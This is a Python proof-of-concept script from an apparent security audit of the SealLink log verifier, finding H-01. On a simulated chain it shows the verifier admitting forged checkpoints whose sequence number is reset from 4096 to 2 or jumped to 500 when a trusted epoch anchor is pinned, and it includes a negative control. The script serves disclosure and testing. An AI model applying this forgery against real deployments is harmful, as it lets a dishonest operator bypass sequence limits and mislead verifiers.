#!/usr/bin/env python3
"""PoC H-01 (HIGH): `TrustedEpochAnchor` Omits `seq` Binding; `_verify_0x14_utxo_chain`
Stops on `checkpoint_txid` Without Checking `rem == anchor.seq` (Arbitrary `seq` Reset/Forgery).

Target: SealLink v1.0.0-draft.19 @ fe8cc226fa1f4105bb15206e7299936c70227b0c
Locations:
  - schemas/log.schema.json:343-363 (`TrustedEpochAnchor` lacks `seq`)
  - tools/seallink_verifier.py:8765-8768 (`_verify_0x14_utxo_chain` stops without verifying `rem`)
  - tools/seallink_verifier.py:8988-8994 (`verify_log_checkpoint` `is_exact_epoch_anchor`)

Exit 0 iff BOTH the exploit reproduces AND negative controls hold.
"""

from __future__ import annotations

import json
import sys
from pathlib import Path

sys.dont_write_bytecode = True
sys.path.insert(0, str(Path(__file__).resolve().parent))

import _audit_helpers as H
import seallink_ref as sl
import seallink_verifier as sv


def main() -> int:
    # Verify TrustedEpochAnchor schema has no `seq` field
    log_schema = json.loads((H.REPO_ROOT / "schemas" / "log.schema.json").read_text(encoding="utf-8"))
    tea_props = log_schema["$defs"]["TrustedEpochAnchor"]["properties"]
    assert "seq" not in tea_props, f"Unexpected seq property: {tea_props}"

    ch = H.make_base_chain(tip_height=200)
    k_o = H.make_kp("op-owner")
    k_cred = H.make_kp("op-cred")
    k_seal = H.make_kp("op-seal")

    op_pin = H.register_name(ch, "id/log-op", k_o, {"link": {"cred": k_cred["xonly"]}}, height=20)
    iss_pin = H.make_role_issuer_pin(op_pin, k_cred)

    gen_txid = H.h32("tea-gen-tx")
    gen_op = {"txid": gen_txid, "vout": 0}
    H.add_confirmed_tx(
        ch,
        gen_txid,
        height=30,
        inputs=[H.make_p2wpkh_input(H.h32("tea-fund"), 0, k_seal, "tf")],
        outputs={"0": {"script_pubkey_hex": k_seal["spk_hex"], "value_sat": 1000}},
    )
    log_id = sl.compute_log_id(H.NETWORK, H.GENESIS, "cred", op_pin["name"], op_pin["registration"], gen_op)

    # Anchor checkpoint TX_ANC sits at seq = 4096 (hitting D19-DEC-1A hard seq <= 4096 ceiling!)
    cp_anc_payload = {
        "type": "seallink-log-checkpoint/1",
        "network": H.NETWORK,
        "genesis": H.GENESIS,
        "role": "cred",
        "issuer": iss_pin,
        "log_id": log_id,
        "genesis_seal_outpoint": gen_op,
        "seq": 4096,
        "prev_checkpoint_id": "44" * 32,
        "prev_log_outpoint": {"txid": H.h32("prev-4095"), "vout": 1},
        "terminal": False,
        "next_log_vout": 1,
        "next_log_policy": k_seal["owner_pol"],
        "batch_count": 0,
        "cumulative_entries_count": 4096,
        "batch_root": sl.EMPTY_BATCH_ROOT,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "checkpoints_root": "55" * 32,
    }
    cp_anc_env = H.sign_bip340_env(cp_anc_payload, k_cred)
    tx_anc = H.h32("tx-anc-4096")
    op14_anc = sl.encode_opreturn(0x14, sl.content_addr(cp_anc_env)).hex()
    H.add_confirmed_tx(
        ch,
        tx_anc,
        height=50,
        inputs=[H.make_p2wpkh_input(H.h32("prev-4095"), 1, k_seal, "anc4096")],
        outputs={
            "0": {"script_pubkey_hex": op14_anc, "value_sat": 0},
            "1": {"script_pubkey_hex": k_seal["spk_hex"], "value_sat": 1000},
        },
        opreturn_hex=op14_anc,
    )

    # Verifier legitimately policy-pins TrustedEpochAnchor at tx_anc (which is seq = 4096!)
    pinned_anchor = {
        "log_id": log_id,
        "issuer_name": op_pin["name"],
        "issuer_registration": op_pin["registration"],
        "genesis_seal_outpoint": gen_op,
        "checkpoint_state_id": sl.checkpoint_state_id(cp_anc_payload),
        "checkpoint_txid": tx_anc,
        "denials_root": sl.SMT_EMPTY_ROOT,
    }

    # EXPLOIT 1: Dishonest operator spends (tx_anc, 1) and RESETS seq from 4096 back to seq = 2!
    # (Bypassing D19-DEC-1A seq <= 4096 ceiling for another 4,095 checkpoints on cold verifiers!)
    cp_reset_payload = {
        "type": "seallink-log-checkpoint/1",
        "network": H.NETWORK,
        "genesis": H.GENESIS,
        "role": "cred",
        "issuer": iss_pin,
        "log_id": log_id,
        "genesis_seal_outpoint": gen_op,
        "seq": 2,
        "prev_checkpoint_id": sl.checkpoint_state_id(cp_anc_payload),
        "prev_log_outpoint": {"txid": tx_anc, "vout": 1},
        "terminal": False,
        "next_log_vout": 1,
        "next_log_policy": k_seal["owner_pol"],
        "batch_count": 0,
        "cumulative_entries_count": 4096,
        "batch_root": sl.EMPTY_BATCH_ROOT,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "checkpoints_root": "66" * 32,
    }
    cp_reset_env = H.sign_bip340_env(cp_reset_payload, k_cred)
    tx_reset = H.h32("tx-reset-seq2")
    op14_reset = sl.encode_opreturn(0x14, sl.content_addr(cp_reset_env)).hex()
    H.add_confirmed_tx(
        ch,
        tx_reset,
        height=60,
        inputs=[H.make_p2wpkh_input(tx_anc, 1, k_seal, "reset2")],
        outputs={
            "0": {"script_pubkey_hex": op14_reset, "value_sat": 0},
            "1": {"script_pubkey_hex": k_seal["spk_hex"], "value_sat": 1000},
        },
        opreturn_hex=op14_reset,
    )
    ch["txs"][tx_anc]["outputs"]["1"]["spent_by_txid"] = tx_reset

    v = H.new_verifier()
    r_reset = v.verify_log_checkpoint(cp_reset_env, tx_reset, sv.ChainView(ch), trusted_epoch_anchor=pinned_anchor)
    print(f"[EXPLOIT] seq=4096 -> seq=2 reset on TrustedEpochAnchor -> verdict={r_reset.verdict}, details={r_reset.details}")
    assert r_reset.verdict == "ADMIT" and r_reset.details["seq"] == 2

    # EXPLOIT 2: Same single physical hop from tx_anc also admits arbitrary forged seq = 500!
    ch2 = H.make_base_chain(tip_height=200)
    ch2["names"] = ch["names"]
    ch2["name_registrations"] = ch["name_registrations"]
    ch2["txs"][gen_txid] = dict(ch["txs"][gen_txid])
    ch2["txs"][tx_anc] = {
        **ch["txs"][tx_anc],
        "outputs": {
            "0": dict(ch["txs"][tx_anc]["outputs"]["0"]),
            "1": {"script_pubkey_hex": k_seal["spk_hex"], "value_sat": 1000},
        },
    }
    cp_jump_payload = {**cp_reset_payload, "seq": 500}
    cp_jump_env = H.sign_bip340_env(cp_jump_payload, k_cred)
    tx_jump = H.h32("tx-jump-seq500")
    op14_jump = sl.encode_opreturn(0x14, sl.content_addr(cp_jump_env)).hex()
    H.add_confirmed_tx(
        ch2,
        tx_jump,
        height=60,
        inputs=[H.make_p2wpkh_input(tx_anc, 1, k_seal, "jump500")],
        outputs={
            "0": {"script_pubkey_hex": op14_jump, "value_sat": 0},
            "1": {"script_pubkey_hex": k_seal["spk_hex"], "value_sat": 1000},
        },
        opreturn_hex=op14_jump,
    )
    ch2["txs"][tx_anc]["outputs"]["1"]["spent_by_txid"] = tx_jump
    r_jump = v.verify_log_checkpoint(cp_jump_env, tx_jump, sv.ChainView(ch2), trusted_epoch_anchor=pinned_anchor)
    print(f"[EXPLOIT] 1-hop seq=500 forgery on TrustedEpochAnchor   -> verdict={r_jump.verdict}, details={r_jump.details}")
    assert r_jump.verdict == "ADMIT" and r_jump.details["seq"] == 500

    # NEGATIVE CONTROL: Without TrustedEpochAnchor (normal genesis walk), a 1-hop tx claiming seq=3 (or seq=2 on hop 3) is REFUSED!
    ch3 = H.make_base_chain(tip_height=200)
    ch3["names"] = ch["names"]
    ch3["name_registrations"] = ch["name_registrations"]
    ch3["txs"][gen_txid] = {
        **ch["txs"][gen_txid],
        "outputs": {"0": {"script_pubkey_hex": k_seal["spk_hex"], "value_sat": 1000}},
    }
    cp1_p = {
        "type": "seallink-log-checkpoint/1",
        "network": H.NETWORK,
        "genesis": H.GENESIS,
        "role": "cred",
        "issuer": iss_pin,
        "log_id": log_id,
        "genesis_seal_outpoint": gen_op,
        "seq": 1,
        "prev_log_outpoint": gen_op,
        "terminal": False,
        "next_log_vout": 1,
        "next_log_policy": k_seal["owner_pol"],
        "batch_count": 0,
        "cumulative_entries_count": 0,
        "batch_root": sl.EMPTY_BATCH_ROOT,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
    }
    cp1_e = H.sign_bip340_env(cp1_p, k_cred)
    tx1 = H.h32("ctrl-tx1")
    op14_1 = sl.encode_opreturn(0x14, sl.content_addr(cp1_e)).hex()
    H.add_confirmed_tx(
        ch3,
        tx1,
        height=40,
        inputs=[H.make_p2wpkh_input(gen_txid, 0, k_seal, "c1")],
        outputs={
            "0": {"script_pubkey_hex": op14_1, "value_sat": 0},
            "1": {"script_pubkey_hex": k_seal["spk_hex"], "value_sat": 1000},
        },
        opreturn_hex=op14_1,
    )
    ch3["txs"][gen_txid]["outputs"]["0"]["spent_by_txid"] = tx1

    # Spend (tx1, 1) claiming seq=3 (should fail genesis hop-count induction!)
    cp_bad_seq3 = {
        **cp_reset_payload,
        "seq": 3,
        "prev_checkpoint_id": sl.checkpoint_state_id(cp1_p),
        "prev_log_outpoint": {"txid": tx1, "vout": 1},
    }
    cp_bad_seq3_e = H.sign_bip340_env(cp_bad_seq3, k_cred)
    tx_bad3 = H.h32("ctrl-tx-bad3")
    op14_b3 = sl.encode_opreturn(0x14, sl.content_addr(cp_bad_seq3_e)).hex()
    H.add_confirmed_tx(
        ch3,
        tx_bad3,
        height=45,
        inputs=[H.make_p2wpkh_input(tx1, 1, k_seal, "cb3")],
        outputs={
            "0": {"script_pubkey_hex": op14_b3, "value_sat": 0},
            "1": {"script_pubkey_hex": k_seal["spk_hex"], "value_sat": 1000},
        },
        opreturn_hex=op14_b3,
    )
    ch3["txs"][tx1]["outputs"]["1"]["spent_by_txid"] = tx_bad3
    r_ctrl = v.verify_log_checkpoint(cp_bad_seq3_e, tx_bad3, sv.ChainView(ch3), trusted_epoch_anchor=None)
    print(f"[CONTROL] genesis walk 1-hop claiming seq=3             -> verdict={r_ctrl.verdict}, code={r_ctrl.refusal_code}")
    assert r_ctrl.verdict == "REFUSE" and r_ctrl.refusal_code == "CHAIN_FRAME_INVALID"

    print("PASS: PoC H-01 reproduced TrustedEpochAnchor seq reset/forgery + negative control verified.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
